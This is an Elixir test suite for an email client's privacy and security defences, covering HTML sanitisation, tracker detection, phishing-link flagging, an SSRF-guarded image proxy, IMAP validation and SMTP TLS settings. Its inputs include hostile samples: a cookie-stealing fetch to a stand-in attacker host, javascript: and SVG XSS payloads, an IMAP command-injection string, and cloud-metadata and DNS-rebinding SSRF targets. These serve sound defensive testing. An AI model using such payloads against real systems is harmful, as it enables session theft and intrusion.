defmodule Cennad.PrivacyAndSsrfTest do
  use Cennad.DataCase, async: true

  alias Cennad.Privacy.{ImageProxy, TrackerInspector}

  describe "TrackerInspector XSS, spy-pixel, CSS-beacon, click-wrapper & phishing defense" do
    test "strips spy pixels, CSS beacons, scripts, tracking params, and click wrappers while flagging disguised links" do
      user_id = Ecto.UUID.generate()

      malicious_html = """
      <html>
        <head>
          <meta http-equiv="refresh" content="0;url=https://evil.example">
          <link rel="stylesheet" href="https://trk.klaviyomail.com/css-open?uid=999">
          <style>
            @import url('https://hs-analytics.net/import-beacon.css');
            .hero { background-image: url("https://t.yesware.com/bg-pixel.png"); color: #222; }
          </style>
        </head>
        <body onload="stealCookies()">
          <script>fetch('https://attacker.tld/' + document.cookie)</script>
          <iframe src="https://attacker.tld/frame"></iframe>

          <p>Legitimate content image:</p>
          <img src="https://cdn.newsletter.org/photos/mountain.jpg" width="600" height="400" onclick="evil()">

          <!-- Known vendor spy pixel -->
          <img src="https://mailtrack.io/trace/mail/123456.png" width="1" height="1">

          <!-- Heuristic hidden custom spy pixel -->
          <img src="https://custom-agency.io/open/9f8a7b6c5d4e.gif" style="display:none">

          <!-- Wrapped SES link with UTM params -->
          <a href="https://abc123.r.eu-west-1.awstrack.me/L0/https:%2F%2Fexample.wales%2Fpost%3Fid%3D7%26utm_source%3Dnewsletter%26mc_eid%3Dxyz/1/0102">Read Post</a>

          <!-- Disguised phishing link -->
          <a href="https://credential-harvest.ru/login">https://id.apple.com/sign-in</a>

          <!-- Dangerous javascript: link -->
          <a href="javascript:alert(1)">Tap Me</a>
        </body>
      </html>
      """

      res =
        TrackerInspector.inspect_and_sanitize(malicious_html,
          user_id: user_id,
          sender_domain: "sender.co.uk"
        )

      clean = res.html_sanitized

      # XSS & dangerous elements completely gone
      refute clean =~ "<script"
      refute clean =~ "<iframe"
      refute clean =~ "<link"
      refute clean =~ "http-equiv"
      refute clean =~ "onload"
      refute clean =~ "onclick"
      refute clean =~ "javascript:"
      refute clean =~ "hs-analytics.net"
      refute clean =~ "yesware.com"
      refute clean =~ "mailtrack.io"
      refute clean =~ "custom-agency.io/open"

      # Legitimate image has NO live `src=` (zero automatic network leak), only inert proxy token
      refute clean =~ " src="
      assert clean =~ "data-cennad-remote-url=\"https://cdn.newsletter.org/photos/mountain.jpg\""
      assert clean =~ "data-cennad-proxy-token=\""
      assert res.remote_image_count == 1

      # Wrapped link statically unwrapped and UTM/Mailchimp params stripped while keeping ?id=7
      assert clean =~ "href=\"https://example.wales/post?id=7\""
      refute clean =~ "utm_source"
      refute clean =~ "mc_eid"
      assert res.unwrapped_link_count == 1
      assert res.stripped_param_count == 2

      # Disguised link caught
      assert [%{visible_domain: "id.apple.com", actual_domain: "credential-harvest.ru"}] =
               res.disguised_links

      # Detections recorded for Klaviyo, HubSpot, Yesware, Mailtrack, Custom Spy Pixel, Amazon SES, URL params
      vendors = Enum.map(res.detections, & &1.vendor)
      assert "Mailtrack" in vendors
      assert "Yesware" in vendors
      assert "HubSpot" in vendors
      assert "Klaviyo" in vendors
      assert "Amazon SES" in vendors
      assert "Custom Spy Pixel" in vendors
    end
  end

  describe "ImageProxy SSRF & Cross-Tenant Token Security" do
    test "binds proxy tokens to user_id so User B can never redeem User A's token" do
      alice_id = Ecto.UUID.generate()
      bob_id = Ecto.UUID.generate()

      token = ImageProxy.sign_url(alice_id, "https://cdn.example.com/photo.jpg")

      assert {:ok, "https://cdn.example.com/photo.jpg"} = ImageProxy.verify_token(alice_id, token)
      assert {:error, :invalid_token} = ImageProxy.verify_token(bob_id, token)
    end

    test "blocks non-HTTPS schemes, loopback, RFC1918, cloud metadata IPs, IPv6 private ranges, and SVG scripts" do
      assert {:error, :https_required} =
               ImageProxy.validate_public_url("http://93.184.216.34/pic.png")

      for forbidden_url <- [
            "https://127.0.0.1/secret.png",
            "https://10.0.0.5/internal.png",
            "https://172.16.10.2/internal.png",
            "https://192.168.1.1/router.png",
            "https://169.254.169.254/latest/meta-data/",
            "https://100.64.1.1/cgnat.png",
            "https://[::1]/loopback.png",
            "https://[fe80::1]/linklocal.png",
            "https://[fc00::1]/ula.png"
          ] do
        assert {:error, :private_ip_blocked} = ImageProxy.validate_public_url(forbidden_url)
      end

      # DNS rebinding check: domain resolving to IPv4-mapped loopback ::ffff:127.0.0.1 is blocked
      evil_resolver = fn _host ->
        {:ok, [{93, 184, 216, 34}, {0, 0, 0, 0, 0, 0xFFFF, 0x7F00, 0x0001}]}
      end

      assert {:error, :private_ip_blocked} =
               ImageProxy.validate_public_url("https://rebind.attacker.tld/img.png",
                 resolver: evil_resolver
               )

      # Public IP + valid PNG succeeds, while image/svg+xml is rejected
      public_resolver = fn _host -> {:ok, [{93, 184, 216, 34}]} end
      user_id = Ecto.UUID.generate()
      token = ImageProxy.sign_url(user_id, "https://images.example.org/banner.png")

      assert {:ok, %{content_type: "image/png", body: "PNGDATA"}} =
               ImageProxy.fetch_image(user_id, token,
                 resolver: public_resolver,
                 http_get: fn _url ->
                   {:ok,
                    %{status: 200, headers: %{"content-type" => ["image/png"]}, body: "PNGDATA"}}
                 end
               )

      assert {:error, :unsupported_media_type} =
               ImageProxy.fetch_image(user_id, token,
                 resolver: public_resolver,
                 http_get: fn _url ->
                   {:ok,
                    %{
                      status: 200,
                      headers: %{"content-type" => ["image/svg+xml"]},
                      body: "<svg onload=alert(1)/>"
                    }}
                 end
               )
    end

    test "enforces mail endpoint SSRF/port guards, IMAP atom/part validation, HTML allowlist, topmost Auth-Results, and token revocation + rate limit" do
      public_resolver = fn _host -> {:ok, [{93, 184, 216, 34}]} end

      assert :ok =
               ImageProxy.validate_mail_endpoint("imap.example.com", 993, [993, 143],
                 enforce_ssrf: true,
                 resolver: public_resolver
               )

      assert {:error, :disallowed_mail_port} =
               ImageProxy.validate_mail_endpoint("imap.example.com", 6379, [993, 143],
                 enforce_ssrf: true,
                 resolver: public_resolver
               )

      assert {:error, :private_ip_blocked} =
               ImageProxy.validate_mail_endpoint("127.0.0.1", 993, [993, 143], enforce_ssrf: true)

      assert {:error, :private_ip_blocked} =
               ImageProxy.validate_mail_endpoint("169.254.169.254", 465, [465, 587],
                 enforce_ssrf: true
               )

      # IMAP flag & MIME part_spec validation
      assert Cennad.IMAP.Wire.valid_flag_atom?("\\Seen")
      assert Cennad.IMAP.Wire.valid_flag_atom?("$NotJunk")
      refute Cennad.IMAP.Wire.valid_flag_atom?("\\Seen)\r\nA99 LOGOUT")
      assert Cennad.IMAP.Wire.valid_part_spec?("1.2.3")
      refute Cennad.IMAP.Wire.valid_part_spec?("1] BODY[HEADER")

      # HTML allowlist drops <svg>/<math> and neutralizes CSS backslash escapes + position: fixed
      tricky_html =
        "<svg><script>1</script></svg><math>x</math><div style=\"position: fixed; background: u/**/\\72l('https://tracker.test/p.gif')\">Safe</div>"

      san = TrackerInspector.inspect_and_sanitize(tricky_html, user_id: Ecto.UUID.generate())
      refute san.html_sanitized =~ "<svg"
      refute san.html_sanitized =~ "<math"
      refute san.html_sanitized =~ "position: fixed"
      assert san.html_sanitized =~ "position: static"

      # Topmost MX Authentication-Results wins over sender-injected bottom header
      forged_raw =
        Enum.join(
          [
            "Authentication-Results: mx.example.com; spf=fail; dkim=fail; dmarc=fail",
            "Authentication-Results: forged.attacker.com; spf=pass; dkim=pass header.d=apple.com; dmarc=pass",
            "From: Apple <security@apple.com>",
            "To: alex@cennad.example",
            "Subject: Verify",
            "",
            "Body"
          ],
          "\r\n"
        )

      prov = forged_raw |> Cennad.MIME.parse() |> Cennad.Provenance.analyze()
      assert prov.trust_level == "suspicious"
      assert prov.auth.dmarc == "fail"

      # Auth rate limiter returns 429 after exceeding window threshold
      CennadWeb.Plugs.AuthRateLimiter.reset!()

      conn1 =
        Plug.Test.conn(:post, "/api/v1/auth/login")
        |> CennadWeb.Plugs.AuthRateLimiter.call(max_requests: 2)

      refute conn1.halted

      conn2 =
        Plug.Test.conn(:post, "/api/v1/auth/login")
        |> CennadWeb.Plugs.AuthRateLimiter.call(max_requests: 2)

      refute conn2.halted

      conn3 =
        Plug.Test.conn(:post, "/api/v1/auth/login")
        |> CennadWeb.Plugs.AuthRateLimiter.call(max_requests: 2)

      assert conn3.halted
      assert conn3.status == 429
      CennadWeb.Plugs.AuthRateLimiter.reset!()
    end

    test "build_smtp_options configures verified TLS cacerts/depth/SNI for both port 465 SSL and port 587 STARTTLS" do
      acc_465 = %Cennad.Mail.MailAccount{
        smtp_host: "smtp.migadu.com",
        smtp_port: 465,
        encrypted_credentials: %{"username" => "u", "password" => "p"}
      }

      opts_465 = Cennad.SMTP.build_smtp_options(acc_465)
      assert opts_465[:ssl] == true
      assert opts_465[:tls] == :never
      assert opts_465[:sockopts][:verify] == :verify_peer
      assert is_list(opts_465[:sockopts][:cacerts]) and opts_465[:sockopts][:cacerts] != []
      assert opts_465[:sockopts][:depth] == 5
      assert opts_465[:sockopts][:server_name_indication] == ~c"smtp.migadu.com"

      acc_587 = %{acc_465 | smtp_port: 587}
      opts_587 = Cennad.SMTP.build_smtp_options(acc_587)
      assert opts_587[:ssl] == false
      assert opts_587[:tls] == :always
      refute Keyword.has_key?(opts_587, :sockopts)
      assert opts_587[:tls_options][:verify] == :verify_peer
      assert opts_587[:tls_options][:depth] == 5
      assert opts_587[:tls_options][:server_name_indication] == ~c"smtp.migadu.com"
      assert is_list(opts_587[:tls_options][:cacerts]) and opts_587[:tls_options][:cacerts] != []
    end

    test "build_smtp_options formats pinned IPv4/IPv6 addresses for gen_smtp_client without FunctionClauseError" do
      acc_465 = %Cennad.Mail.MailAccount{
        smtp_host: "smtp.migadu.com",
        smtp_port: 465,
        encrypted_credentials: %{"username" => "u", "password" => "p"}
      }

      opts_ipv4 = Cennad.SMTP.build_smtp_options(acc_465, {141, 94, 97, 118})
      assert opts_ipv4[:relay] == ~c"141.94.97.118"
      assert opts_ipv4[:sockopts][:server_name_indication] == ~c"smtp.migadu.com"

      ipv6 = {0x2001, 0x0DB8, 0, 0, 0, 0, 0, 1}
      opts_ipv6_465 = Cennad.SMTP.build_smtp_options(acc_465, ipv6)
      assert opts_ipv6_465[:relay] == ~c"2001:db8::1"
      assert :inet6 in opts_ipv6_465[:sockopts]
      assert opts_ipv6_465[:sockopts][:server_name_indication] == ~c"smtp.migadu.com"

      acc_587 = %{acc_465 | smtp_port: 587}
      opts_ipv6_587 = Cennad.SMTP.build_smtp_options(acc_587, ipv6)
      assert opts_ipv6_587[:relay] == ~c"2001:db8::1"
      assert opts_ipv6_587[:sockopts] == [:inet6]
      assert opts_ipv6_587[:tls_options][:server_name_indication] == ~c"smtp.migadu.com"

      # Smoke-check against gen_smtp_client using a closed local port so connect fails cleanly
      # without raising FunctionClauseError inside :gen_smtp_client.to_string/1
      {:ok, sock} = :gen_tcp.listen(0, [:binary, {:ip, {127, 0, 0, 1}}, active: false])
      {:ok, closed_port} = :inet.port(sock)
      :ok = :gen_tcp.close(sock)

      local_opts =
        Cennad.SMTP.build_smtp_options(%{acc_587 | smtp_port: closed_port}, {127, 0, 0, 1})
        |> Keyword.put(:retries, 0)

      res =
        :gen_smtp_client.send_blocking(
          {"u@example.com", ["to@example.com"], "Subject: Test\r\n\r\nBody"},
          local_opts
        )

      assert {:error, _, _} = res
    end

    test "exempts legitimate ESP click-trackers and Google/shortener redirects when auth passes, while still catching failed-auth & phishing links" do
      user_id = Ecto.UUID.generate()
      passed_auth = %{auth: %{spf: "pass", dkim: "pass", dkim_aligned: true, dmarc: "pass"}}
      failed_auth = %{auth: %{spf: "pass", dkim: "pass", dkim_aligned: false, dmarc: "fail"}}

      esp_html = """
      <html><body>
        <a href="https://adorama.cmail19.com/t/r-l-123/abc/">https://www.adorama.com/deal</a>
        <a href="https://mpb.cmail20.com/t/r-l-456/def/">https://www.mpb.com/camera</a>
        <a href="https://u18493072.ct.sendgrid.net/ls/click?upn=xyz">https://www.flintsauctions.com/lots</a>
        <a href="https://c17j3.r.sp1-brevo.net/mk/cl/f/abc">https://download-center.dxo.com/trial</a>
        <a href="https://c.vialoops.com/track/click/123">https://cardboard.ai/update</a>
      </body></html>
      """

      esp_res =
        TrackerInspector.inspect_and_sanitize(esp_html,
          user_id: user_id,
          sender_domain: "adorama.com",
          provenance: passed_auth
        )

      assert esp_res.disguised_links == []
      assert Enum.any?(esp_res.detections, &(&1.kind == "click_wrapper"))

      # Microsoft own-org tracking subdomain wrapping aka.ms shortener & Google Business/Redirect
      ms_html = """
      <a href="https://clicks.customeremail.microsoftrewards.com/f/a/123">https://aka.ms/rewards</a>
      """

      ms_res =
        TrackerInspector.inspect_and_sanitize(ms_html,
          user_id: user_id,
          sender_domain: "customeremail.microsoftrewards.com",
          provenance: passed_auth
        )

      assert ms_res.disguised_links == []

      google_html = """
      <a href="https://www.google.com/url?q=https://us04web.zoom.us/j/123">https://us04web.zoom.us/j/123</a>
      <a href="https://business.google.com/dashboard/l/123">https://retaildemo.example</a>
      """

      google_res =
        TrackerInspector.inspect_and_sanitize(google_html,
          user_id: user_id,
          sender_domain: "google.com",
          provenance: passed_auth
        )

      assert google_res.disguised_links == []
      assert google_res.html_sanitized =~ "https://us04web.zoom.us/j/123"

      # Failed authentication (DMARC fail) using SendGrid tracker MUST still flag disguised link
      failed_res =
        TrackerInspector.inspect_and_sanitize(
          ~s(<a href="https://u18493072.ct.sendgrid.net/ls/click?upn=xyz">https://www.paypal.com/login</a>),
          user_id: user_id,
          sender_domain: "spoof.example",
          provenance: failed_auth
        )

      assert [%{visible_domain: "www.paypal.com", actual_domain: "u18493072.ct.sendgrid.net"}] =
               failed_res.disguised_links

      # Arbitrary domain even with passing auth wrapping id.apple.com MUST still flag phishing!
      phish_res =
        TrackerInspector.inspect_and_sanitize(
          ~s(<a href="https://evil-bank.com/auth">https://id.apple.com</a>),
          user_id: user_id,
          sender_domain: "evil-bank.com",
          provenance: passed_auth
        )

      assert [%{visible_domain: "id.apple.com", actual_domain: "evil-bank.com"}] =
               phish_res.disguised_links
    end
  end
end
